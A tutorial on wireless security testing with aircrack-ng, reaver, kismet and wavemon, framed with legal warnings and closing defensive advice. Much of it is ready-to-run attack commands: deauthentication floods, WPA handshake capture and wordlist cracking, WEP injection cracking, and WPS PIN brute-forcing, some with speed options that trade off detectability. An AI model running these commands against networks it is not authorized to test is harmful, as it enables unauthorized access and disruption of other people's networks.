# Wireless Security Tools Guide

Tools for wireless network auditing and security testing.

## Tools Overview

| Tool | Purpose |
|------|---------|
| aircrack-ng | WiFi security auditing suite |
| reaver | WPS attack tool |
| kismet | Wireless network detector |
| wavemon | Wireless network monitor |

## ⚠️ Legal Warning

**IMPORTANT**: Only test wireless networks you own or have explicit permission to test. Unauthorized access to wireless networks is illegal in most jurisdictions.

## aircrack-ng Suite

### Preparation

```bash
# Check wireless interface
iwconfig

# Put interface in monitor mode
sudo airmon-ng start wlan0
# Creates wlan0mon interface

# Kill interfering processes
sudo airmon-ng check kill
```

### Scan for Networks

```bash
# Scan for access points
sudo airodump-ng wlan0mon

# Output shows:
# - BSSID (MAC address)
# - PWR (signal strength)
# - CH (channel)
# - ENC (encryption)
# - ESSID (network name)

# Focus on specific channel
sudo airodump-ng --channel 6 wlan0mon

# Focus on specific AP and save capture
sudo airodump-ng --bssid <AP-MAC> --channel <CH> -w capture wlan0mon
```

### WPA/WPA2 Capture

```bash
# 1. Start capture
sudo airodump-ng --bssid <AP-MAC> --channel <CH> -w wpa_capture wlan0mon

# 2. Wait for WPA handshake or force deauth
# (In another terminal)
sudo aireplay-ng --deauth 10 -a <AP-MAC> wlan0mon
# This sends deauth packets to force reconnection

# 3. When you see "WPA handshake: <BSSID>" in airodump-ng, stop

# 4. Crack with wordlist
aircrack-ng -w /usr/share/wordlists/rockyou.txt wpa_capture-01.cap
```

### WEP Cracking (Deprecated)

```bash
# Capture IVs
sudo airodump-ng --bssid <AP-MAC> --channel <CH> -w wep_capture wlan0mon

# Speed up with packet injection
sudo aireplay-ng --arpreplay -b <AP-MAC> wlan0mon

# Crack when enough IVs collected
aircrack-ng wep_capture-01.cap
```

### Example Workflow

```bash
# 1. Enable monitor mode
sudo airmon-ng start wlan0

# 2. Scan for targets
sudo airodump-ng wlan0mon
# Note: BSSID, Channel of target

# 3. Capture handshake
sudo airodump-ng --bssid <BSSID> --channel <CH> -w capture wlan0mon

# 4. Deauth to force handshake (new terminal)
sudo aireplay-ng --deauth 10 -a <BSSID> wlan0mon

# 5. Crack (after handshake captured)
aircrack-ng -w wordlist.txt capture-01.cap

# 6. Cleanup
sudo airmon-ng stop wlan0mon
sudo systemctl start NetworkManager
```

## reaver (WPS Attacks)

### Basic Usage

```bash
# Scan for WPS-enabled APs
sudo wash -i wlan0mon

# Brute force WPS PIN
sudo reaver -i wlan0mon -b <AP-MAC> -vv

# With specific channel
sudo reaver -i wlan0mon -b <AP-MAC> -c <channel> -vv

# Faster (but more detectable)
sudo reaver -i wlan0mon -b <AP-MAC> -vv -d 0 -T 0.5

# Save progress
sudo reaver -i wlan0mon -b <AP-MAC> -vv -s session.wpc

# Resume session
sudo reaver -i wlan0mon -b <AP-MAC> -vv -s session.wpc -r
```

### Options

```bash
-i  # Interface
-b  # BSSID (MAC)
-c  # Channel
-vv # Verbose
-d  # Delay between attempts
-T  # Timeout period
-s  # Session file
-r  # Resume
```

## kismet

### Basic Usage

```bash
# Start kismet server
sudo kismet

# Web interface
# Open browser to http://localhost:2501

# Command line
kismet -c wlan0mon

# Save to file
kismet -c wlan0mon -t capture --daemonize
```

### Features

- **Web UI**: Modern web interface at localhost:2501
- **Detection**: WiFi, Bluetooth, SDR
- **Logging**: pcap, JSON, XML
- **Alerts**: Suspicious activity detection

### Configuration

```bash
# Edit config
sudo nano /etc/kismet/kismet.conf

# Or create override
nano ~/.kismet/kismet_site.conf

# Example config:
source=wlan0mon
log_prefix=/home/user/kismet_logs
```

## wavemon

### Network Monitoring

```bash
# Launch wavemon
wavemon

# Keyboard shortcuts:
# F1: Interface info
# F2: Level histogram
# F3: Scan window
# F4: Preferences
# q: Quit

# Command line mode
wavemon -i wlan0
```

## Common Scenarios

### Test Your Own WiFi Security

```bash
# 1. Check if WPS enabled
sudo wash -i wlan0mon

# 2. If WPS enabled, it's vulnerable
# Disable WPS on your router!

# 3. Test password strength
# Capture handshake from your network
sudo airodump-ng wlan0mon
# Capture handshake
# Try to crack with common wordlists
aircrack-ng -w /usr/share/wordlists/rockyou.txt capture.cap

# If cracked quickly, use stronger password!
```

### Monitor Wireless Activity

```bash
# Start kismet
sudo kismet -c wlan0mon

# Monitor in web UI
firefox http://localhost:2501

# Look for:
# - Unknown devices
# - Weak encryption (WEP, open)
# - Suspicious SSIDs
# - Deauth attacks
```

### Troubleshooting

```bash
# Interface not in monitor mode
sudo airmon-ng check kill
sudo airmon-ng start wlan0

# Can't inject packets
sudo aireplay-ng --test wlan0mon

# Adapter not supporting monitor mode
# Need compatible adapter (Atheros, Ralink, Realtek chipsets)

# Check chipset
lsusb
iwconfig
```

## Cleanup

```bash
# Stop monitor mode
sudo airmon-ng stop wlan0mon

# Restart NetworkManager
sudo systemctl start NetworkManager

# Or reboot
sudo reboot
```

## Compatible Hardware

### Recommended Adapters

- **Alfa AWUS036ACH**: 802.11ac, dual-band
- **Alfa AWUS036NHA**: 802.11n, good range
- **TP-Link TL-WN722N v1**: Cheap, works well (v1 only!)
- **Panda PAU09**: Budget option

### Check Compatibility

```bash
# Check chipset
lsusb
lspci | grep -i wireless

# Check driver
lsmod | grep -i wifi
```

## Quick Reference

```bash
# Monitor mode
sudo airmon-ng start wlan0

# Scan
sudo airodump-ng wlan0mon

# Capture handshake
sudo airodump-ng --bssid <MAC> --channel <CH> -w capture wlan0mon
sudo aireplay-ng --deauth 10 -a <MAC> wlan0mon

# Crack
aircrack-ng -w wordlist.txt capture-01.cap

# WPS attack
sudo wash -i wlan0mon
sudo reaver -i wlan0mon -b <MAC> -vv

# Monitor
sudo kismet -c wlan0mon

# Cleanup
sudo airmon-ng stop wlan0mon
```

## Best Practices

1. **Only test your own networks** or networks you have permission to test
2. **Check local laws** regarding wireless security testing
3. **Document testing** with proper authorization
4. **Use for defense** - test your own security, improve it
5. **Respect privacy** - don't collect unnecessary data

## Defensive Measures

### Secure Your WiFi

```bash
# Use WPA3 or WPA2 with strong password
# Minimum 12 characters, mixed case, numbers, symbols

# Disable WPS
# Check router settings

# Hide SSID (security through obscurity)
# Not very effective but doesn't hurt

# MAC filtering
# Whitelist known devices

# Monitor for attacks
# Use kismet to detect deauth attacks, suspicious activity
```

---

**Remember**: Wireless security testing should only be done on networks you own or have explicit written permission to test. Unauthorized wireless network access is illegal!

---

End of Documentation
